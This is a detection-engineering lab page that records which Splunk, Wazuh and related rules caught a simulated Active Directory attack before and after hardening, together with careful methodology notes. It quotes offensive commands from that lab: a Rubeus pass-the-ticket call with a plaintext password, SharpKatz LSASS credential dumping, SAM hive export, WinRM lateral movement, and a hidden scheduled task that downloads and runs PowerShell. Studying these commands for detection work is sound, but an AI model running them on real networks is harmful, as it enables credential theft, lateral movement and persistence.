# v4 Coverage Matrix - before/after detection verdicts

The artefact v4 exists to produce. One column per state of the estate: the un-hardened
before-run, one per hardening bundle, and the full after-run. Built incrementally as each
measurement happens, never written at the end - a before/after table assembled afterwards
proves nothing, which is the whole argument of [the v4 plan](README.md).

**Every cell carries the SPL that produced it and the raw result.** A verdict without the query
behind it cannot be checked by a reader or by me, and this lab has already recorded two cells
that were reasoned about rather than run and turned out wrong. The cost of the extra lines is
the point of them.

## Where each part is

| Part | What it holds |
| ---- | ------------- |
| This page | the marks, [every verdict side by side](#consolidated-verdicts---before-step-7-step-9-side-by-side), and what the phase numbers mean |
| [1. Before hardening](coverage-matrix-1-before.md) | the attack of 6 November against every rule |
| [2. The hardening](coverage-matrix-2-hardening.md) | five bundles of changes, each measured on its own |
| [3. The same attack again](coverage-matrix-3-step-7.md) | step 7, on 4 December |
| [4. With steady internet](coverage-matrix-4-step-9.md) | a second benign window, three faults of the lab itself, and step 9 |
| [5. After the runs](coverage-matrix-5-after-the-runs.md) | the second reading of the data, the changes of 28 December, the search of the domain controller, and what is still open |

Until 29 December 2026 all of this was one page. It grew past the size that GitHub displays, so it was divided. No wording was
changed, only the links. Where a sentence says "above" or "below" about something that is not on the same page, it is in one of
the parts.

## Marks

| Mark | Meaning |
| ---- | ------- |
| **M** | Measured - the phase ran against this state and the result was recorded |
| **→** | Carried forward; not re-measured against this state |
| **✓ fires** | The shipped rule returns at least one row for the attack |
| **✗ silent** | The attack ran and the shipped rule returns nothing |
| **N/E** | Not executable - the phase was not run, so there is no verdict to give |
| **⊘ blocked** | A control prevented the attack, and the prevention left **no telemetry to detect** |

`⊘ blocked` was added on 9 November, forced by the first hardening measurement that produced it,
and it exists because the other three marks cannot express a hardening success. See
[the bundle 2 measurement](coverage-matrix-2-hardening.md#bundle-2-measured-9-nov-2026---lsa-protection-blocks-the-attack-and-erases-the-evidence):
after LSA Protection, a credential dump fails and Sysmon records nothing that differs from idle
polling. Written as `✗ silent` that reads as a detection regression; written as `N/E` it claims
the phase was not run. **It is neither - the attack ran and lost**, and a before/after table with
no mark for that will score every effective control as a coverage loss.

`✗ silent` and `N/E` are kept apart deliberately. Silent is a finding about the rule; N/E is a
gap in the run. Collapsing them would let an unrun phase read as a working detection.

**How a verdict is obtained.** By re-running the shipped search verbatim over a window that
contains the attack - not by reading triggered-alert history. ~~Two~~ **Three** of the fifteen
attack-facing searches ship with `enableSched = 0` and never run on a schedule at all (`#12` Verify
Account Lockout, `#13` RC4 Anomaly, `#15` Large Outbound Transfer - corrected 3 Dec 2026), so for
those an absent alert carries no information. Where the search as run differs from `savedsearches.conf` in any
way, the difference is stated in the cell.
(All three have been scheduled since [28 December 2026](coverage-matrix-5-after-the-runs.md#change-window-28-december-2026), after the last run.)

That rule is strict on purpose, because a near-miss version of a search answers a different
question. This column has now produced five instances of it (corrected 5 Dec 2026; previously said
"four", the table and the enumeration below it already counted five), across two independent passes,
and they are worth listing together because the shape repeats:

| Where | The mistake | What it would have claimed |
| ----- | ----------- | -------------------------- |
| `#2` | the shipped OneDrive allowlist clause omitted | every OneDrive row as a finding |
| `#15` | a per-flow filter in place of the rule's 10-minute sum | a firing row read as "below threshold" |
| Suricata, exfil | grouped by `alert.signature`, null for `flow`/`http` | "Suricata is blind to the exfil" |
| `60104` noise floor | grouped by `targetUserName`, null for 744 of 764 events | the attack's own `4771`s read as the benign floor |
| fired-alert history | `\| rest /services/` instead of `/servicesNS/-/-/` | "the undocumented rule has never fired" - it fired 28 times |

The first two were caught by re-running verbatim, the third by its author, the fourth by the row
counts not adding up against an earlier timechart, the fifth by an audit-log query asked for a
different reason. **The fourth is the instructive case**,
because an empty result makes a reader suspicious and a *partial* one does not - it came back
with twenty plausible rows and nothing about it looked wrong. Had the hourly totals not already
been on record, the estate's benign audit-failure floor would have been written down as failed
Kerberos authentication, which is exactly backwards: those twenty rows were the attack.

So: **an empty result is a claim about a query until a control proves it is a claim about the
world - and a partial result is the same claim wearing better clothes.**

**Which version of the rules this column was measured against.** A verdict is only meaningful
against a named rule text, and in this lab the repo and the running instance are not the same
thing: the Splunk host has no outbound internet, so
[the app is deployed there by hand](../detections/README.md) rather than pulled. (28 December 2026: it does have it now, a
connection from it to `smtp.gmail.com` on port 587 opens. The app is still deployed by hand.) The timeline
that applies to every cell above:

| When | What changed |
| ---- | ------------ |
| 31 Oct | `renderXml=1` on all three Windows hosts - Sysmon `source` moves `WinEventLog:` → `XmlWinEventLog:` |
| 3 Nov | `485811a` adds the C2 OneDrive allowlist, the `tstark` etype allowlist, the telemetry exclusions and the IPv6 branch on Large Outbound |
| 3 Nov | that package deployed to the live Splunk instance; `\| rest` reads back 18 searches, 15 scheduled |
| 6 Nov | this column measured |

So every cell here was measured against the post-3-November rule text, allowlists included -
which is why `#4`'s allowlist could be observed not suppressing the attack, and why `#2`'s
OneDrive allowlist was in force and still had a gap. A measurement taken against the pre-`485811a`
text would be answering a different question and is not comparable to these.

The distinction that matters more than the version is **deployed search versus ad-hoc SPL.**
Every cell above was run as ad-hoc SPL copied from `savedsearches.conf` at `HEAD`, not by
triggering the deployed saved search, and the two can diverge if the host's app is behind the
repo. They are not known to diverge here, and that was checked rather than assumed: the 3 November
deployment packaged `485811a`, and `git diff 485811a..HEAD` on `savedsearches.conf` returns three
changed lines, all of them `description =` text about what the 20 October screenshots preserve.
No `search =` line differs, so the query text run ad-hoc at `HEAD` is the query text deployed on
the host. A first draft of this paragraph claimed the file had not changed at all, which the diff
contradicted - the claim that survives is narrower and is the one that matters.

**Clock.** Splunk `_time` is CET and equals the time the attack happened, which two independent
checks fix: the IPv4 exfil's own server response carries `Date: 16:27:16 GMT` against a Splunk
`_time` of `17:27:09`, exactly +1h, and the `4740` lockout at `_time 11:32:05` matches the second
`kerbrute bruteuser` reported the account locked. The `+1h` discrepancy noted during the benign
baseline is in the DC's rendering inside the event body, not in `_time`; timestamps in this
matrix need no adjustment.

## Consolidated verdicts - before, step 7, step 9 side by side

This table is an **index, not a new measurement.** Every cell transcribes a verdict that one of the
dated sections below already produced by running the shipped search verbatim; it makes no claim those
sections do not, and where a cell needs a number or a caveat it is in the section named in that row's
phase. It exists because the artefact v4 promised is a before/after view, and the measurements that
feed it are now spread across three runs and forty sections.

Three states: **before** (un-hardened, 6 Nov 2026), **step 7** (hardened, 4 Dec 2026), **step 9**
(hardened with steady internet, IPv4-only, 25-26 Dec 2026). Step 9 was scoped to phases 8 to 12 only,
so phases 1 to 7 read `N/E` in its column by scope, not by failure. Marks are as defined above.

| Phase | Rule / control | Before (6 Nov) | Step 7 (4 Dec) | Step 9 (25-26 Dec) |
| ----- | -------------- | -------------- | -------------- | ------------------ |
| 1 recon | `#11` Kerbrute User Enum | ✗ silent (structural - DC writes no `0x6`) | ✗ silent (structural) | N/E |
| 2 spray | `#5` Password Spray | ✗ silent (one account below threshold) | ✗ silent (below threshold) | N/E |
| 2 spray | `#6` Spray Success | ✓ fires (+ 1 FP) | ✓ fires | N/E |
| 2c lockout | `#12` Verify Account Lockout | ✓ fires (output unusable) | ✓ fires (output unusable) | N/E |
| 3 LOLBin | `#1` LOLBin Execution | N/E (never executed) | N/E | N/E |
| 4a roast | `#3` Kerberoast RC4 | ✗ silent (by design) | ✗ silent (by design) | N/E |
| 4a roast | `#4` Kerberoast User-SPN | ✓ fires | ✓ fires | N/E |
| 4a roast | `#13` RC4 Anomaly | ✗ silent (read the wrong message type) | ✗ silent (RC4 refused, none issued) | N/E |
| 5 C2 | `#2` Beacon from user-writable path | ✓ fires (SPIDERMAN, [on reconnects only](coverage-matrix-5-after-the-runs.md#both-c2-rules-fired-on-reconnects-and-neither-saw-a-session)) | ✓ fires (SPIDERMAN, on reconnects only) | N/E |
| 5 C2 | `#14` Sliver C2 Beacon by JA4 | ✓ fires (1 of 2 hosts, on reconnects only) | fires, 1 of 2 (on reconnects only; threshold slipped) | N/E |
| 6 PtT | no Splunk rule | no coverage, nothing alerts | no coverage | N/E |
| 7 WinRM | Sigma only, not deployed | logic matches 6 of 7, no Splunk alert | logic matches, not deployed | N/E |
| 7 WinRM | Wazuh `92110`, built in | [✓ fires, level 4](coverage-matrix-5-after-the-runs.md#winrm-was-alerted-on-in-both-runs-at-level-4) | ✓ fires, level 4 | N/E |
| 8 LSASS | `#10` LSASS Access | ✓ fires (THEPUNISHER, pre-PPL) | THEPUNISHER ⊘ blocked (RunAsPPL) · SPIDERMAN ✗ silent (no priv) | THEPUNISHER ⊘ blocked · SPIDERMAN ✗ silent |
| 9b SAM dump | `#7` SAM Hive Dump | N/E (not run 6 Nov) | ✓ fires | ✓ fires |
| 9c DCSync | `#8` DCSync from non-DC | N/E (not run, and [the rule could not have matched](coverage-matrix-5-after-the-runs.md#8-could-not-have-matched-even-with-its-input)) | N/E | N/E |
| 10 persistence | `#9` Scheduled Task | ✓ fires (1 of 1) | ✓ fires (1 of 1) | ✓ fires (1 of 1) |
| 11 SMB exfil | host firewall SMB block | no such control in the un-hardened estate (see note) | blocks the attempt | blocks, same packet signature |
| 11 SMB exfil | `#15` Large Outbound | (measured with phase 12, see note) | ✗ silent (correct - blocked before data leaves) | ✗ silent (correct) |
| 12 C2 exfil | `#15` Large Outbound | ✓ fires (before-run exfils, 14.3 MB IPv4 + 66.8 MB IPv6 - see note) | ✓ fires (25 of 25 buckets) | ✓ fires (1 bucket, 14.35 MB) |

**The one before/after reversal is phase 8.** `#10` fired in the before run because SharpKatz read
LSASS on an un-hardened THEPUNISHER; after bundle 2 the same assembly is stopped by `RunAsPPL` before
it reaches `OpenProcess`, and the stop leaves no telemetry (`⊘ blocked`), while on SPIDERMAN the
attack never clears the privilege gap (`✗ silent`, structural). Every other detection cell holds its
verdict across all three runs it was measured in.

**Phase 11 changed meaning between the before run and step 7, and the table reflects that.** The
[phase register](#phase-register---what-this-matrixs-phase-numbers-actually-point-at) recorded phases
11 and 12 in the before run as "two exfil transfers", both measured together under
[`#15`](coverage-matrix-1-before.md#15---large-outbound-transfer-phases-11-and-12--fires-on-both-exfils-plus-one-false-positive)
(the 14.3 MB IPv4 and 66.8 MB IPv6 rows). The un-hardened estate had no host firewall SMB block, so
there was nothing for a phase-11 "SMB attempt" to be blocked by. The SMB-attempt framing of phase 11
is a step-7 refinement, introduced once the block existed to measure against; its before cell is
blank for that reason, not because a measurement is missing.

**The other three layers are not in this table.** Wazuh, Suricata and Zeek were measured for the
before run and step 7 (their sections carry those verdicts), but step 9 did not re-check them, so a
step-9 column for them would be `N/E` across the board and would say nothing. (Two Wazuh rules were read
for step 9 [on 26 December](coverage-matrix-5-after-the-runs.md#wazuh-in-step-9-two-rules), and the phase 7 row above is the one Wazuh rule
listed here, because no Splunk search covers that phase.) Where a non-Splunk layer
is the only one that sees an attack - phase 1's Zeek `KDC_ERR_C_PRINCIPAL_UNKNOWN`, phase 11's Zeek
`S0` flows - that is in the phase's own section.

**The table is the three runs, and stops there.** On 28 December, after the last of them, the held rules were deployed:
the WinRM row has a Splunk search now, `#2` no longer needs a reconnecting implant, and `#8` has its input and a search
that can read it. No attack has been run since, so no cell above changes. See [the change window](coverage-matrix-5-after-the-runs.md#change-window-28-december-2026).

**Why the `N/E` cells are empty.** Phase 3 was never run in v4. 9b was left out of the first run and run in the other
two. 9c had failed in v2, and repairing it in the middle would have changed the estate between the columns. The
reasoning is with [the first column](coverage-matrix-1-before.md#before-run---un-hardened-baseline-6-nov-2026). Step 9 was scoped to phases 8 to 12.

## Phase register - what this matrix's phase numbers actually point at

Built 11 Nov 2026, before writing the step 7 hand-over, because **this mapping existed nowhere.**
The matrix labels cells `2a`, `4a`, `5b`, `9c`; `v2/02_attack_playbook.md` has eight phases
numbered differently; `v3/README.md` names phases in prose with no numbers at all. Three schemes,
no key.

It has already cost one error in this project: an instruction in this session pointed an operator
at *"phase 6 in the playbook"* for Pass-the-Ticket. Playbook phase 6 is credential dumping. **Had it
been run, the wrong phase would have executed and the wrong cell been measured, and nothing in the
output would have said so.**

| Matrix phase | What it is | Where the commands are |
| ------------ | ---------- | ---------------------- |
| **1** | `kerbrute userenum` | `v2` **PHASE 1**, step 1.5 |
| **2 / 2a / 2c** | password spray, and the lockout it provokes | `v2` **PHASE 2** |
| **3** | LOLBin execution | `v2` **PHASE 3** - **never executed, N/E in both columns** |
| **4a** | Kerberoasting | `v2` **PHASE 4** |
| **5a / 5b** | Sliver implant and C2 beacon | `v2` **PHASE 5** |
| **6** | Pass-the-Ticket | **no playbook entry** - `v3/README.md` prose only: `Rubeus asktgt /user:SQLService` on SPIDERMAN with the cracked credential |
| **7** | WinRM lateral movement | **no playbook entry** - `v3` prose only: SPIDERMAN → THEPUNISHER, port 5985 |
| **8** | LSASS access | `v2` **PHASE 6**, the dump half |
| **9b** | SAM hive via `reg save` | `v2` **PHASE 6**, step 6.2 - ~~**N/E in v4**~~ N/E in the before-run, run in step 7 and step 9 (28 Dec 2026) |
| **9c** | DCSync | `v2` **PHASE 6**, step 6.4 - **N/E in v4; it also failed in v2** |
| **10** | scheduled-task persistence | `v2` **PHASE 7** |
| **11, 12** | exfiltration, two transfers | `v2` **PHASE 8** |

### Two phases have no written commands anywhere

**Phases 6 and 7 - Pass-the-Ticket and WinRM lateral movement - exist only as v3 prose.** They are
not in the playbook. Phase 6 is the cell where both bundle 4a and bundle 4b were predicted to act,
and phase 7 is the lane the firewall work deliberately kept open. **The two phases carrying the
sharpest predictions in step 7 are the two with no reproducible procedure**, which means their
re-run depends on an operator reconstructing them from a paragraph.

That is recorded as a gap in the project, not as a note about the hand-over.

**Partly closed, 11 Nov 2026 - v3's screenshots recover the Pass-the-Ticket procedure.** Archived
captures from the v3 run (20 Oct) document phase 6 exactly: over a Sliver session on SPIDERMAN,
`execute-assembly Rubeus.exe asktgt /user:SQLService /password:MYpassword123# /domain:MARVEL.LOCAL
/dc:192.168.182.135 /ptt` (Rubeus v1.6.4). It is reproducible now, and further v3 captures (below) recover phase 7 as well, so neither phase
is reconstruction-from-prose any longer.

**And they fix the un-hardened baseline this phase's step-7 prediction is measured against.** In v3,
Rubeus derived an `rc4_hmac` hash and the request **succeeded** - "TGT request successful", and the
imported ticket carried `KeyType: rc4_hmac`. That is the `4768` `0x17` RC4 TGT the matrix discusses,
captured at source. The step-7 prediction is that after lever 4 this exact call **fails**: Rubeus
asks specifically for a Kerberos TGT with an RC4 key and has no NTLM path to fall back to, unlike
the interactive logon in the Nov 10 `rc4test` probe. The before-behaviour is now evidence rather
than inference, so a failure in step 7 is a clean measurement of lever 4.

**And a further set of v3 captures recovers phases 7, 8 and 10, with two before/after baselines that
matter.**

- **Phase 7 - WinRM lateral.** From SPIDERMAN: `Invoke-Command -ComputerName THEPUNISHER
  -Authentication Kerberos -AsJob -ScriptBlock { ... }`, which produced a second Sliver session on
  THEPUNISHER (`frankcastle`). Bundle 3b **deliberately left WinRM open east-west**, so step 7
  should still succeed and still raise no Splunk alert (Sigma-only coverage). This is the lane the
  firewall work kept open on purpose; a *failure* here would be a regression, not a win.
- **Phase 8 - LSASS, and the cleanest bundle-2 before/after in the project.** In v3,
  `execute-assembly SharpKatz.exe --Command logonpasswords` **on THEPUNISHER** recovered
  the domain administrator's credential from CredMan, in clear (the value is in `v2/01_lab_setup.md`;
  it is not repeated in this analysis doc). THEPUNISHER now carries `RunAsPPL`
  (bundle 2), so step 7's SharpKatz should return **nothing** - SharpKatz reads LSASS cross-process
  and the implant is not a PPL. Note this is a different access pattern from the Task Manager dump
  tested in bundle 2 (in-process .NET assembly vs a GUI dump), but both cross the same PPL boundary,
  so the prediction holds and the cell gets two independent attack paths against one control.
- **Phase 10 - persistence.** `Register-ScheduledTask -TaskName "Updater" -Action (powershell
  -WindowStyle Hidden -c IEX(DownloadString update.ps1)) -Trigger AtLogOn -Principal (SYSTEM,
  RunLevel Highest)`. It should still fire `#9` on `4698`; nothing in five bundles touches
  scheduled-task creation.

**A Defender-timing nuance that bears on the signature freeze.** On 20 Oct the implant **ran** -
the Sliver session established and Windows Security showed "No current threats" - and Defender's
`ExclusionPath`/`ExclusionProcess`/`ExclusionExtension` were all empty, so the bypass was genuine,
not a misconfigured exclusion. Defender quarantined the same-named binary only on 22 Oct, after a
signature update. So this implant's detection depends on a definition that post-dates its first run,
and the freeze pins definitions at the current (up-to-date) state - step 7 should therefore catch
it, but the dependency is why the freeze was recorded as a confound rather than ignored.

> **Corrected 23 December.** The freeze did not pin the definitions, and they moved during step 7
> itself. See [the history](coverage-matrix-2-hardening.md#the-cost-declared-rather-than-discovered-later).


### One thing the register surfaced on the way past

`v2`'s own phase 6 write-up already states: *"Defender real-time scan flagged `reg save HKLM\SAM`
on behaviour (**EC1116/1117**), not just signature"*, and that **AMSI blocked the Mimikatz DCSync
call in memory** - *"the control that actually worked against DCSync"*.

So Defender detection events were documented in this repository in v2, while the v4 Defender
section asserted that none existed in the index. The claim was
[corrected on 10 November](coverage-matrix-1-before.md#defender-the-fifth-layer-nobody-counted---measured-9-nov-2026) from
`_indextime` evidence; this is a second, independent corroboration that was sitting in the
repository the whole time.

**And AMSI is a ~~seventh~~ sixth layer with no cell**, named in the lab's own playbook as the only thing
that stopped DCSync. The matrix counts Splunk, Wazuh, Suricata, Zeek, and now Defender. It does not
count AMSI, and the phase it blocked is marked N/E - so the one control with a confirmed block in
this estate's history appears nowhere in its coverage measurement.
